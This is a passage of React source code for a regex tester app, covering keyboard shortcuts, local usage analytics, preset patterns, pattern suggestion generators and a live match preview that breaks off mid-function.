    'Ctrl+3': { action: 'focus-test-cases', description: 'Focus test cases' },
    'Ctrl+4': { action: 'focus-code', description: 'Focus code generator' },
    
    // Flags Toggle
    'Alt+g': { action: 'toggle-global', description: 'Toggle global flag' },
    'Alt+i': { action: 'toggle-case-insensitive', description: 'Toggle case insensitive flag' },
    'Alt+m': { action: 'toggle-multiline', description: 'Toggle multiline flag' },
    'Alt+s': { action: 'toggle-dotall', description: 'Toggle dotall flag' },
    
    // Analytics & Learning
    'Ctrl+Shift+a': { action: 'toggle-analytics', description: 'Toggle analytics panel' },
    'Ctrl+Shift+l': { action: 'toggle-learning', description: 'Toggle learning panel' },
    'F1': { action: 'show-learning', description: 'Show learning hub' },
    
    // Preset Patterns
    'Ctrl+p': { action: 'show-presets', description: 'Show preset patterns' },
    'Ctrl+Shift+p': { action: 'quick-preset', description: 'Quick preset selector' },
    
    // Clear Operations
    'Ctrl+Delete': { action: 'clear-all', description: 'Clear all inputs' },
    'Ctrl+Shift+Delete': { action: 'clear-tests', description: 'Clear test cases' },
    
    // Export/Import
    'Ctrl+e': { action: 'export-pattern', description: 'Export pattern' },
    'Ctrl+Shift+e': { action: 'export-all', description: 'Export all data' },
    'Ctrl+i': { action: 'import-pattern', description: 'Import pattern' }
  };

  // Parse key combination
  const parseKeyCombination = (event) => {
    const parts = [];
    
    if (event.ctrlKey || event.metaKey) parts.push('Ctrl');
    if (event.shiftKey) parts.push('Shift');
    if (event.altKey) parts.push('Alt');
    
    // Ignore modifier keys themselves
    if (!['Control', 'Shift', 'Alt', 'Meta'].includes(event.key)) {
      parts.push(event.key);
    }
    
    return parts.join('+');
  };

  // Execute shortcut action
  const executeShortcut = useCallback((action, event) => {
    event.preventDefault();
    event.stopPropagation();

    const actions = {
      'toggle-help': () => setShowShortcutsHelp(prev => !prev),
      'close-modals': () => {
        setShowShortcutsHelp(false);
        setShowLearningPanel(false);
        // Close any other modals
      },
      'save-pattern': () => saveCurrentPattern(),
      'save-pattern-as': () => savePatternAs(),
      'load-pattern': () => loadPatternDialog(),
      'new-pattern': () => clearAll(),
      'duplicate-pattern': () => duplicatePattern(),
      'run-test': () => testRegex(),
      'run-all-tests': () => runAllTestCases(),
      'toggle-live-preview': () => toggleLivePreview(),
      'generate-code': () => generateCodeSnippets(),
      'copy-code': () => copyToClipboard(),
      'focus-pattern': () => document.getElementById('pattern-input')?.focus(),
      'focus-test-text': () => document.getElementById('test-text')?.focus(),
      'focus-test-cases': () => document.querySelector('.test-case-input')?.focus(),
      'focus-code': () => document.querySelector('.code-snippet')?.focus(),
      'toggle-global': () => handleFlagChange('global'),
      'toggle-case-insensitive': () => handleFlagChange('caseInsensitive'),
      'toggle-multiline': () => handleFlagChange('multiline'),
      'toggle-dotall': () => handleFlagChange('dotAll'),
      'toggle-analytics': () => setAnalyticsView(prev => prev === 'overview' ? 'patterns' : 'overview'),
      'toggle-learning': () => setShowLearningPanel(prev => !prev),
      'show-learning': () => setShowLearningPanel(true),
      'show-presets': () => scrollToPresets(),
      'quick-preset': () => showQuickPresetSelector(),
      'clear-all': () => clearAll(),
      'clear-tests': () => clearAllTestCases(),
      'export-pattern': () => exportPattern(),
      'export-all': () => exportAllData(),
      'import-pattern': () => importPatternDialog()
    };

    if (actions[action]) {
      actions[action]();
      showShortcutFeedback(action);
    }
  }, []);

  // Show visual feedback for shortcut execution
  const showShortcutFeedback = (action) => {
    const shortcutName = Object.entries(shortcuts).find(([_, data]) => data.action === action)?.[0];
    if (shortcutName) {
      // Create a temporary visual feedback
      const feedback = document.createElement('div');
      feedback.className = 'shortcut-feedback';
      feedback.textContent = `✓ ${shortcutName}`;
      feedback.style.cssText = `
        position: fixed;
        top: 20px;
        right: 20px;
        background: var(--accent-color);
        color: white;
        padding: 10px 15px;
        border-radius: 6px;
        font-size: 14px;
        font-weight: bold;
        z-index: 10000;
        animation: slideInRight 0.3s ease, fadeOut 0.3s ease 1.5s forwards;
      `;
      
      document.body.appendChild(feedback);
      setTimeout(() => {
        if (document.body.contains(feedback)) {
          document.body.removeChild(feedback);
        }
      }, 2000);
    }
  };

  // Handle keydown events
  const handleKeyDown = useCallback((event) => {
    if (!shortcutsEnabled) return;

    const combination = parseKeyCombination(event);
    const shortcut = shortcuts[combination];

    if (shortcut) {
      executeShortcut(shortcut.action, event);
      setActiveShortcuts(prev => new Set(prev).add(combination));
    }
  }, [shortcutsEnabled, executeShortcut]);

  // Handle keyup events
  const handleKeyUp = useCallback((event) => {
    const combination = parseKeyCombination(event);
    setActiveShortcuts(prev => {
      const newSet = new Set(prev);
      newSet.delete(combination);
      return newSet;
    });
  }, []);

  // Add global event listeners
  useEffect(() => {
    if (shortcutsEnabled) {
      document.addEventListener('keydown', handleKeyDown);
      document.addEventListener('keyup', handleKeyUp);
      
      return () => {
        document.removeEventListener('keydown', handleKeyDown);
        document.removeEventListener('keyup', handleKeyUp);
      };
    }
  }, [shortcutsEnabled, handleKeyDown, handleKeyUp]);

  return {
    shortcuts,
    activeShortcuts,
    shortcutsEnabled,
    setShortcutsEnabled
  };
};

const { 
  shortcuts, 
  activeShortcuts, 
 // shortcutsEnabled, 
 // setShortcutsEnabled 
} = useKeyboardShortcuts();

  // Pattern Usage Analytics Hook
const usePatternAnalytics = () => {
  const STORAGE_KEYS = {
    PATTERN_HISTORY: 'regex-pattern-history',
    PERFORMANCE_HISTORY: 'regex-performance-history',
    USAGE_STATS: 'regex-usage-stats'
  };

  // Load analytics from localStorage
  const loadAnalytics = useCallback(() => {
    try {
      const patternHistory = JSON.parse(localStorage.getItem(STORAGE_KEYS.PATTERN_HISTORY) || '[]');
      const performanceHistory = JSON.parse(localStorage.getItem(STORAGE_KEYS.PERFORMANCE_HISTORY) || '[]');
      const usageStats = JSON.parse(localStorage.getItem(STORAGE_KEYS.USAGE_STATS) || '{}');
      
      return {
        patternHistory,
        performanceHistory,
        usageStats,
        commonMistakes: analyzeCommonMistakes(patternHistory),
        patternCategories: analyzePatternCategories(patternHistory)
      };
    } catch (error) {
      console.error('Error loading analytics:', error);
      return {
        patternHistory: [],
        performanceHistory: [],
        usageStats: {},
        commonMistakes: [],
        patternCategories: {}
      };
    }
  }, []);

  // Save analytics to localStorage
  const saveAnalytics = useCallback((analytics) => {
    try {
      localStorage.setItem(STORAGE_KEYS.PATTERN_HISTORY, JSON.stringify(analytics.patternHistory));
      localStorage.setItem(STORAGE_KEYS.PERFORMANCE_HISTORY, JSON.stringify(analytics.performanceHistory));
      localStorage.setItem(STORAGE_KEYS.USAGE_STATS, JSON.stringify(analytics.usageStats));
    } catch (error) {
      console.error('Error saving analytics:', error);
    }
  }, []);

  // Record pattern usage
  const recordPatternUsage = useCallback((pattern, testText, matches, executionTime, complexity, error = null) => {
    const timestamp = new Date().toISOString();
    const patternRecord = {
      id: `${timestamp}-${Math.random().toString(36).substr(2, 9)}`,
      pattern,
      testTextLength: testText?.length || 0,
      matchesCount: matches?.length || 0,
      executionTime,
      complexity,
      error: error?.message || null,
      timestamp,
      flags: getFlagString(),
      success: !error && matches !== null
    };

    const performanceRecord = {
      id: patternRecord.id,
      pattern,
      executionTime,
      matchesCount: matches?.length || 0,
      testTextLength: testText?.length || 0,
      complexity,
      timestamp
    };

    const analytics = loadAnalytics();
    
    // Add new records (limit history to 1000 entries)
    analytics.patternHistory = [patternRecord, ...analytics.patternHistory].slice(0, 1000);
    analytics.performanceHistory = [performanceRecord, ...analytics.performanceHistory].slice(0, 1000);
    
    // Update usage stats
    analytics.usageStats = updateUsageStats(analytics.usageStats, patternRecord);
    
    // Re-analyze common mistakes and categories
    analytics.commonMistakes = analyzeCommonMistakes(analytics.patternHistory);
    analytics.patternCategories = analyzePatternCategories(analytics.patternHistory);

    saveAnalytics(analytics);
    return analytics;
  }, [loadAnalytics, saveAnalytics]);

  // Update usage statistics
  const updateUsageStats = (currentStats, patternRecord) => {
    const stats = { ...currentStats };
    
    stats.totalTests = (stats.totalTests || 0) + 1;
    stats.successfulTests = (stats.successfulTests || 0) + (patternRecord.success ? 1 : 0);
    stats.failedTests = (stats.failedTests || 0) + (patternRecord.success ? 0 : 1);
    
    // Update average complexity
    const totalComplexity = (stats.averageComplexity || 0) * (stats.totalTests - 1) + patternRecord.complexity;
    stats.averageComplexity = totalComplexity / stats.totalTests;
    
    // Update most used pattern
    const patternCounts = stats.patternCounts || {};
    patternCounts[patternRecord.pattern] = (patternCounts[patternRecord.pattern] || 0) + 1;
    stats.patternCounts = patternCounts;
    
    const mostUsed = Object.entries(patternCounts).reduce((max, [pattern, count]) => 
      count > max.count ? { pattern, count } : max, { pattern: '', count: 0 }
    );
    stats.mostUsedPattern = mostUsed.pattern;
    
    // Update peak usage time
    const hour = new Date(patternRecord.timestamp).getHours();
    const hourCounts = stats.hourlyUsage || {};
    hourCounts[hour] = (hourCounts[hour] || 0) + 1;
    stats.hourlyUsage = hourCounts;
    
    const peakHour = Object.entries(hourCounts).reduce((max, [hour, count]) => 
      count > max.count ? { hour, count } : max, { hour: '', count: 0 }
    );
    stats.peakUsageTime = `${peakHour.hour}:00`;
    
    return stats;
  };

  // Analyze common mistakes
  const analyzeCommonMistakes = (patternHistory) => {
    const mistakes = [];
    const errorPatterns = {};
    
    patternHistory.forEach(record => {
      if (record.error) {
        const errorKey = record.error.toLowerCase();
        errorPatterns[errorKey] = (errorPatterns[errorKey] || 0) + 1;
      }
    });
    
    // Categorize common errors
    Object.entries(errorPatterns)
      .sort(([,a], [,b]) => b - a)
      .slice(0, 10)
      .forEach(([error, count]) => {
        const suggestion = getErrorSuggestion(error);
        if (suggestion) {
          mistakes.push({
            error,
            count,
            frequency: (count / patternHistory.length) * 100,
            suggestion
          });
        }
      });
    
    return mistakes;
  };

  // Get suggestions for common errors
  const getErrorSuggestion = (error) => {
    const errorLower = error.toLowerCase();
    
    if (errorLower.includes('invalid') && errorLower.includes('group')) {
      return 'Check your group syntax. Use ( ) for capturing groups or (?: ) for non-capturing groups.';
    }
    
    if (errorLower.includes('unterminated') && errorLower.includes('character class')) {
      return 'Make sure all character classes [ ] are properly closed.';
    }
    
    if (errorLower.includes('unterminated') && errorLower.includes('group')) {
      return 'Make sure all parentheses ( ) are properly closed and balanced.';
    }
    
    if (errorLower.includes('invalid escape')) {
      return 'Check your escape sequences. Valid escapes: \\d, \\w, \\s, \\D, \\W, \\S, etc.';
    }
    
    if (errorLower.includes('quantifier')) {
      return 'Check your quantifier syntax. Valid: *, +, ?, {n}, {n,}, {n,m}';
    }
    
    if (errorLower.includes('lookbehind')) {
      return 'Lookbehinds may not be supported in all browsers. Check browser compatibility.';
    }
    
    return 'Review your pattern syntax and ensure all special characters are properly escaped.';
  };

  // Analyze pattern categories
  const analyzePatternCategories = (patternHistory) => {
    const categories = {
      email: { count: 0, patterns: [] },
      url: { count: 0, patterns: [] },
      phone: { count: 0, patterns: [] },
      date: { count: 0, patterns: [] },
      number: { count: 0, patterns: [] },
      text: { count: 0, patterns: [] },
      validation: { count: 0, patterns: [] },
      extraction: { count: 0, patterns: [] },
      replacement: { count: 0, patterns: [] },
      other: { count: 0, patterns: [] }
    };
    
    patternHistory.forEach(record => {
      const category = categorizePattern(record.pattern, record.testTextLength);
      categories[category].count++;
      if (!categories[category].patterns.includes(record.pattern)) {
        categories[category].patterns.push(record.pattern);
      }
    });
    
    return categories;
  };

  // Categorize patterns
  const categorizePattern = (pattern, testTextLength) => {
    const patternLower = pattern.toLowerCase();
    
    if (patternLower.includes('@') && patternLower.includes('\\.') && patternLower.includes('[a-z]')) {
      return 'email';
    }
    
    if (patternLower.includes('http') || patternLower.includes('www') || patternLower.includes('://')) {
      return 'url';
    }
    
    if (patternLower.includes('\\d{3}') && patternLower.includes('\\d{4}')) {
      return 'phone';
    }
    
    if (patternLower.includes('\\d{4}') && patternLower.includes('\\d{2}') && patternLower.includes('\\d{2}')) {
      return 'date';
    }
    
    if (patternLower.includes('\\d') && !patternLower.includes('[a-z]') && pattern.length < 20) {
      return 'number';
    }
    
    if (patternLower.includes('^') && patternLower.includes('$') && testTextLength > 0) {
      return 'validation';
    }
    
    if (patternLower.includes('.*') || patternLower.includes('.+') || patternLower.includes('\\w+')) {
      return 'extraction';
    }
    
    if (pattern.includes('|') && pattern.length > 10) {
      return 'replacement';
    }
    
    if (pattern.length < 10) {
      return 'text';
    }
    
    return 'other';
  };

  // Get performance trends
  const getPerformanceTrends = (performanceHistory, timeRange) => {
    const now = new Date();
    const cutoff = getCutoffDate(now, timeRange);
    
    const filteredHistory = performanceHistory.filter(record => 
      new Date(record.timestamp) >= cutoff
    );
    
    const trends = {
      averageExecutionTime: 0,
      averageMatches: 0,
      performanceByComplexity: {},
      timeSeries: []
    };
    
    if (filteredHistory.length === 0) return trends;
    
    // Calculate averages
    trends.averageExecutionTime = filteredHistory.reduce((sum, record) => 
      sum + record.executionTime, 0) / filteredHistory.length;
    
    trends.averageMatches = filteredHistory.reduce((sum, record) => 
      sum + record.matchesCount, 0) / filteredHistory.length;
    
    // Group by complexity
    const complexityGroups = {};
    filteredHistory.forEach(record => {
      const complexityLevel = getComplexityLevel(record.complexity);
      if (!complexityGroups[complexityLevel]) {
        complexityGroups[complexityLevel] = [];
      }
      complexityGroups[complexityLevel].push(record.executionTime);
    });
    
    Object.entries(complexityGroups).forEach(([level, times]) => {
      trends.performanceByComplexity[level] = times.reduce((a, b) => a + b, 0) / times.length;
    });
    
    // Create time series data
    const timeSeriesData = {};
    filteredHistory.forEach(record => {
      const dateKey = getTimeSeriesKey(new Date(record.timestamp), timeRange);
      if (!timeSeriesData[dateKey]) {
        timeSeriesData[dateKey] = { executionTime: 0, matches: 0, count: 0 };
      }
      timeSeriesData[dateKey].executionTime += record.executionTime;
      timeSeriesData[dateKey].matches += record.matchesCount;
      timeSeriesData[dateKey].count++;
    });
    
    trends.timeSeries = Object.entries(timeSeriesData)
      .map(([date, data]) => ({
        date,
        executionTime: data.executionTime / data.count,
        matches: data.matches / data.count
      }))
      .sort((a, b) => a.date.localeCompare(b.date));
    
    return trends;
  };

  // Helper functions
  const getCutoffDate = (now, timeRange) => {
    const cutoff = new Date(now);
    switch (timeRange) {
      case '7d': cutoff.setDate(now.getDate() - 7); break;
      case '30d': cutoff.setDate(now.getDate() - 30); break;
      case '90d': cutoff.setDate(now.getDate() - 90); break;
      default: cutoff.setFullYear(2000); // All time
    }
    return cutoff;
  };

  const getTimeSeriesKey = (date, timeRange) => {
    switch (timeRange) {
      case '7d': return date.toISOString().split('T')[0]; // Daily
      case '30d': return date.toISOString().split('T')[0]; // Daily
      case '90d': 
        const week = Math.floor(date.getDate() / 7);
        return `${date.getFullYear()}-W${week}`; // Weekly
      default: 
        return `${date.getFullYear()}-${date.getMonth() + 1}`; // Monthly
    }
  };

  const getComplexityLevel = (score) => {
    if (score < 25) return 'Low';
    if (score < 50) return 'Medium';
    if (score < 75) return 'High';
    return 'Very High';
  };

  // Clear analytics data
  const clearAnalytics = () => {
    localStorage.removeItem(STORAGE_KEYS.PATTERN_HISTORY);
    localStorage.removeItem(STORAGE_KEYS.PERFORMANCE_HISTORY);
    localStorage.removeItem(STORAGE_KEYS.USAGE_STATS);
    return loadAnalytics();
  };

  // Export analytics data
  const exportAnalytics = () => {
    const analytics = loadAnalytics();
    const data = {
      exportDate: new Date().toISOString(),
      analytics
    };
    
    const blob = new Blob([JSON.stringify(data, null, 2)], { 
      type: 'application/json' 
    });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `regex-analytics-${new Date().toISOString().split('T')[0]}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  return {
    loadAnalytics,
    recordPatternUsage,
    getPerformanceTrends,
    clearAnalytics,
    exportAnalytics
  };
};
  const { 
  loadAnalytics, 
  recordPatternUsage, 
  getPerformanceTrends,
  clearAnalytics,
  exportAnalytics 
} = usePatternAnalytics();


  // Debounce timer reference
  const debounceTimerRef = React.useRef(null);

  // Common regex patterns for quick selection
  const commonPatterns = [
    {
      name: 'Email',
      pattern: '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}',
      description: 'Matches email addresses'
    },
    {
      name: 'URL',
      pattern: 'https?:\\/\\/(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)',
      description: 'Matches URLs starting with http:// or https://'
    },
    {
      name: 'Phone Number (US)',
      pattern: '\\b\\d{3}[-.]?\\d{3}[-.]?\\d{4}\\b',
      description: 'Matches US phone numbers in various formats'
    },
    {
      name: 'IP Address',
      pattern: '\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b',
      description: 'Matches IPv4 addresses'
    },
    {
      name: 'Date (YYYY-MM-DD)',
      pattern: '\\d{4}-\\d{2}-\\d{2}',
      description: 'Matches dates in YYYY-MM-DD format'
    },
    {
      name: 'HTML Tag',
      pattern: '<([a-zA-Z][a-zA-Z0-9]*)\\b[^>]*>(.*?)<\\/\\1>',
      description: 'Matches HTML tags and their content'
    }
  ];

  useEffect(() => {
    setPresetPatterns(commonPatterns);
    generateExplanation();
    generateSuggestions();
  }, [pattern, flags]);

  useEffect(() => {
    analyzeCompatibility(pattern, flags);
  }, [pattern, flags, analyzeCompatibility]);

  useEffect(() => {
  const analysis = analyzePatternComplexity(pattern);
  setComplexityAnalysis(analysis);
}, [pattern, analyzePatternComplexity]);

// Load analytics on component mount
useEffect(() => {
  const analytics = loadAnalytics();
  setUsageAnalytics(analytics);
}, [loadAnalytics]);

// Update analytics when patterns are tested
useEffect(() => {
  if (pattern && testText) {
    const analytics = recordPatternUsage(
      pattern,
      testText,
      matches,
      matchStats.executionTime,
      complexityAnalysis.overallScore,
      error ? { message: error } : null
    );
    setUsageAnalytics(analytics);
  }
}, [pattern, testText, matches, matchStats.executionTime, complexityAnalysis.overallScore, error, recordPatternUsage]);

useEffect(() => {
  const progress = loadProgress();
  setLearningProgress(progress);
}, [loadProgress]);

// Record practice when patterns are tested
useEffect(() => {
  if (pattern && testText && matches !== null) {
    const updatedProgress = recordPractice(
      learningProgress,
      pattern,
      testText,
      matches,
      complexityAnalysis.overallScore,
      !error && matches.length >= 0
    );
    setLearningProgress(updatedProgress);
    saveProgress(updatedProgress);
  }
}, [pattern, testText, matches, complexityAnalysis.overallScore, error, recordPractice, saveProgress]);


  // Smart Suggestions Generator
  const generateSuggestions = useCallback(() => {
    if (!pattern || pattern.length < 2) {
      setSuggestions([]);
      return;
    }

    const newSuggestions = [];
    
    // Analyze pattern type and generate alternatives
    const patternAnalysis = analyzePattern(pattern);
    
    // Generate suggestions based on pattern type
    if (patternAnalysis.type) {
      const typeSuggestions = generateTypeBasedSuggestions(patternAnalysis);
      newSuggestions.push(...typeSuggestions);
    }

    // Generate strict/loose alternatives
    const strictLooseSuggestions = generateStrictLooseAlternatives(pattern, patternAnalysis);
    newSuggestions.push(...strictLooseSuggestions);

    // Generate optimization suggestions
    const optimizationSuggestions = generateOptimizationSuggestions(pattern, patternAnalysis);
    newSuggestions.push(...optimizationSuggestions);

    // Generate common alternative patterns
    const commonAlternatives = generateCommonAlternatives(pattern);
    newSuggestions.push(...commonAlternatives);

    // Remove duplicates and limit to 6 suggestions
    const uniqueSuggestions = Array.from(
      new Map(newSuggestions.map(s => [s.pattern, s])).values()
    ).slice(0, 6);

    setSuggestions(uniqueSuggestions);
  }, [pattern]);

  // Pattern Analysis
  const analyzePattern = (pattern) => {
    const analysis = {
      type: null,
      elements: [],
      quantifiers: [],
      characterClasses: [],
      hasAnchors: false,
      hasGroups: false
    };

    // Check for common pattern types
    if (pattern.includes('@') && pattern.includes('.')) {
      analysis.type = 'email';
    } else if (pattern.includes('http') || pattern.includes('www') || pattern.includes('://')) {
      analysis.type = 'url';
    } else if (pattern.includes('\\d{3}') && pattern.includes('\\d{4}')) {
      analysis.type = 'phone';
    } else if (pattern.includes('\\d{1,3}\\.') && pattern.includes('\\d{1,3}')) {
      analysis.type = 'ip';
    } else if (pattern.includes('\\d{4}-\\d{2}-\\d{2}')) {
      analysis.type = 'date';
    } else if (pattern.includes('<') && pattern.includes('>')) {
      analysis.type = 'html';
    }

    // Analyze pattern elements
    if (pattern.includes('^') || pattern.includes('$')) {
      analysis.hasAnchors = true;
    }
    if (pattern.includes('(') && pattern.includes(')')) {
      analysis.hasGroups = true;
    }
    if (pattern.includes('[') && pattern.includes(']')) {
      analysis.characterClasses.push('character-class');
    }
    if (pattern.includes('\\d')) {
      analysis.elements.push('digits');
    }
    if (pattern.includes('\\w')) {
      analysis.elements.push('word-characters');
    }
    if (pattern.includes('\\s')) {
      analysis.elements.push('whitespace');
    }

    return analysis;
  };

  // Generate type-based suggestions
  const generateTypeBasedSuggestions = (analysis) => {
    const suggestions = [];
    
    switch (analysis.type) {
      case 'email':
        suggestions.push(
          {
            pattern: '^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}$',
            description: 'Strict email validation with start/end anchors',
            type: 'strict',
            improvements: ['Anchors ensure full string match', 'Prevents partial matches']
          },
          {
            pattern: '\\b[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}\\b',
            description: 'Word-boundary email matching',
            type: 'flexible',
            improvements: ['Finds emails within text', 'Uses word boundaries']
          },
          {
            pattern: '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}',
            description: 'Basic email pattern (your current version)',
            type: 'current',
            improvements: ['Simple and effective', 'Good for most cases']
          }
        );
        break;

      case 'phone':
        suggestions.push(
          {
            pattern: '^\\d{3}[-.]?\\d{3}[-.]?\\d{4}$',
            description: 'Strict phone number format',
            type: 'strict',
            improvements: ['Exact format matching', 'Start/end anchors']
          },
          {
            pattern: '\\b\\d{3}[-.]?\\d{3}[-.]?\\d{4}\\b',
            description: 'Flexible phone number with word boundaries',
            type: 'flexible',
            improvements: ['Finds phones in text', 'Allows separators']
          },
          {
            pattern: '\\d{10}',
            description: 'Simple 10-digit phone number',
            type: 'simple',
            improvements: ['Very strict', 'No separators allowed']
          }
        );
        break;

      case 'url':
        suggestions.push(
          {
            pattern: '^https?:\\/\\/(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)$',
            description: 'Complete URL validation',
            type: 'strict',
            improvements: ['Full URL validation', 'Protocol required']
          },
          {
            pattern: '\\b(?:https?:\\/\\/)?(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)',
            description: 'Flexible URL matching',
            type: 'flexible',
            improvements: ['Optional protocol', 'Finds URLs in text']
          }
        );
        break;

      case 'date':
        suggestions.push(
          {
            pattern: '^\\d{4}-(0[1-9]|1[0-2])-(0[1-9]|[12]\\d|3[01])$',
            description: 'Strict date validation',
            type: 'strict',
            improvements: ['Validates month and day ranges', 'Prevents invalid dates']
          },
          {
            pattern: '\\d{4}-\\d{2}-\\d{2}',
            description: 'Basic date pattern',
            type: 'flexible',
            improvements: ['Simple format', 'Good for extraction']
          }
        );
        break;
    }

    return suggestions;
  };

  // Generate strict/loose alternatives
  const generateStrictLooseAlternatives = (pattern, analysis) => {
    const suggestions = [];
    
    // Convert to strict version (add anchors)
    if (!analysis.hasAnchors && pattern.length > 3) {
      suggestions.push({
        pattern: `^${pattern}$`,
        description: 'Strict version with start/end anchors',
        type: 'strict',
        improvements: ['Ensures full string match', 'Prevents partial matching']
      });
    }

    // Convert to loose version (remove anchors if present)
    if (analysis.hasAnchors) {
      const loosePattern = pattern.replace(/^\^/, '').replace(/\$$/, '');
      if (loosePattern !== pattern) {
        suggestions.push({
          pattern: loosePattern,
          description: 'Flexible version without anchors',
          type: 'flexible',
          improvements: ['Finds matches within text', 'More permissive']
        });
      }
    }

    // Quantifier alternatives
    if (pattern.includes('+') || pattern.includes('*')) {
      const quantifiedPattern = pattern.replace(/\+/g, '{1,}').replace(/\*/g, '{0,}');
      if (quantifiedPattern !== pattern) {
        suggestions.push({
          pattern: quantifiedPattern,
          description: 'Explicit quantifier version',
          type: 'explicit',
          improvements: ['More readable', 'Explicit repetition ranges']
        });
      }
    }

    // Character class alternatives
    if (pattern.includes('\\d')) {
      const wordCharPattern = pattern.replace(/\\d/g, '[0-9]');
      if (wordCharPattern !== pattern) {
        suggestions.push({
          pattern: wordCharPattern,
          description: 'Explicit digit character class',
          type: 'readable',
          improvements: ['More readable', 'Same functionality']
        });
      }
    }

    if (pattern.includes('\\w')) {
      const wordCharPattern = pattern.replace(/\\w/g, '[a-zA-Z0-9_]');
      if (wordCharPattern !== pattern) {
        suggestions.push({
          pattern: wordCharPattern,
          description: 'Explicit word character class',
          type: 'readable',
          improvements: ['More explicit', 'Easier to understand']
        });
      }
    }

    return suggestions;
  };

  // Generate optimization suggestions
  const generateOptimizationSuggestions = (pattern, analysis) => {
    const suggestions = [];
    
    // Optimize character classes
    if (pattern.includes('[a-zA-Z]')) {
      const optimized = pattern.replace(/\[a-zA-Z\]/g, flags.caseInsensitive ? '[a-z]' : '[a-zA-Z]');
      if (optimized !== pattern) {
        suggestions.push({
          pattern: optimized,
          description: 'Optimized character class',
          type: 'optimized',
          improvements: ['More efficient', 'Smaller pattern']
        });
      }
    }

    // Remove unnecessary escapes
    const unnecessaryEscapes = pattern.match(/(\\[^dDwWsSbB0-9])/g);
    if (unnecessaryEscapes) {
      const cleaned = pattern.replace(/\\([^dDwWsSbB0-9])/g, '$1');
      if (cleaned !== pattern) {
        suggestions.push({
          pattern: cleaned,
          description: 'Cleaned unnecessary escapes',
          type: 'optimized',
          improvements: ['Cleaner syntax', 'Removed redundant escapes']
        });
      }
    }

    // Suggest non-capturing groups
    if (pattern.includes('(') && !pattern.includes('?:')) {
      const nonCapturing = pattern.replace(/\((?!\?[:=!<])/g, '(?:');
      if (nonCapturing !== pattern && nonCapturing.split('(?:').length === pattern.split('(').length) {
        suggestions.push({
          pattern: nonCapturing,
          description: 'Non-capturing groups',
          type: 'optimized',
          improvements: ['Better performance', 'Cleaner match results']
        });
      }
    }

    return suggestions;
  };

  // Generate common alternatives
  const generateCommonAlternatives = (pattern) => {
    const suggestions = [];
    
    // Common quantifier alternatives
    const quantifierMap = [
      { from: '\\d+', to: '\\d{1,}', description: 'Explicit one-or-more digits' },
      { from: '\\d*', to: '\\d{0,}', description: 'Explicit zero-or-more digits' },
      { from: '\\w+', to: '\\w{1,}', description: 'Explicit one-or-more word chars' },
      { from: '\\w*', to: '\\w{0,}', description: 'Explicit zero-or-more word chars' },
    ];

    quantifierMap.forEach(({ from, to, description }) => {
      if (pattern.includes(from)) {
        const alternative = pattern.replace(new RegExp(from.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'g'), to);
        if (alternative !== pattern) {
          suggestions.push({
            pattern: alternative,
            description,
            type: 'alternative',
            improvements: ['More explicit', 'Clearer intent']
          });
        }
      }
    });

    // Common character class alternatives
    const charClassMap = [
      { from: '[0-9]', to: '\\d', description: 'Shorthand digit class' },
      { from: '[a-zA-Z0-9_]', to: '\\w', description: 'Shorthand word character class' },
      { from: '[ \\t\\r\\n]', to: '\\s', description: 'Shorthand whitespace class' },
    ];

    charClassMap.forEach(({ from, to, description }) => {
      if (pattern.includes(from)) {
        const alternative = pattern.replace(new RegExp(from.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'g'), to);
        if (alternative !== pattern) {
          suggestions.push({
            pattern: alternative,
            description,
            type: 'alternative',
            improvements: ['More concise', 'Standard shorthand']
          });
        }
      }
    });

    return suggestions;
  };

  // Apply suggestion
  const applySuggestion = (suggestionPattern) => {
    setPattern(suggestionPattern);
    setShowSuggestions(true);
  };

  // Debounced live preview function
  const updateLivePreview = useCallback(() => {
  if (!livePreview.enabled || !pattern || !testText) {
    setLivePreview(prev => ({
      ...prev,
      highlightedText: testText,
      matchCount: 0,
      isProcessing: false
    }));
    return;
  }

  setLivePreview(prev => ({ ...prev, isProcessing: true }));

  try {
    const startTime = performance.now();
    const flagString = getFlagString();
    const regex = new RegExp(pattern, flagString);
    
    let highlightedText = '';
    let lastIndex = 0;
    let matchCount = 0;
    const matchesArray = [];

    if (flags.global) {
      let match;
      while ((match = regex.exec(testText)) !== null) {
        matchCount++;
        highlightedText += testText.slice(lastIndex, match.index);
        highlightedText += `<mark class="live-match" data-match-index="${matchCount}">${match[0]}</mark>`;
        lastIndex = match.index + match[0].length;
        
        matchesArray.push({
          match: match[0],
          index: match.index,
          groups: match.slice(1),
          length: match[0].length
        });
      }
    } else {
      const match = regex.exec(testText);
      if (match) {
        matchCount = 1;
        highlightedText += testText.slice(0, match.index);
        highlightedText += `<mark class="live-match" data-match-index="1">${match[0]}</mark>`;
        highlightedText += testText.slice(match.index + match[0].length);
        
        matchesArray.push({
          match: match[0],
          index: match.index,
          groups: match.slice(1),
          length: match[0].length
        });
      }
    }

    if (lastIndex < testText.length) {
      highlightedText += testText.slice(lastIndex);
    }

    if (matchCount === 0) {
      highlightedText = testText;
    }

    const executionTime = performance.now() - startTime;
    
    // Calculate statistics for live preview
    const stats = calculateStatistics(matchesArray, testText, pattern, executionTime);
    setMatchStats(stats);

    setMatches(matchesArray);
    setLivePreview(prev => ({
      ...prev,
      highlightedText,
      matchCount,
      isProcessing: false,
      lastUpdate: Date.now()
    }));
    setError('');

  } catch (err) {
    setLivePreview(prev => ({
      ...prev,
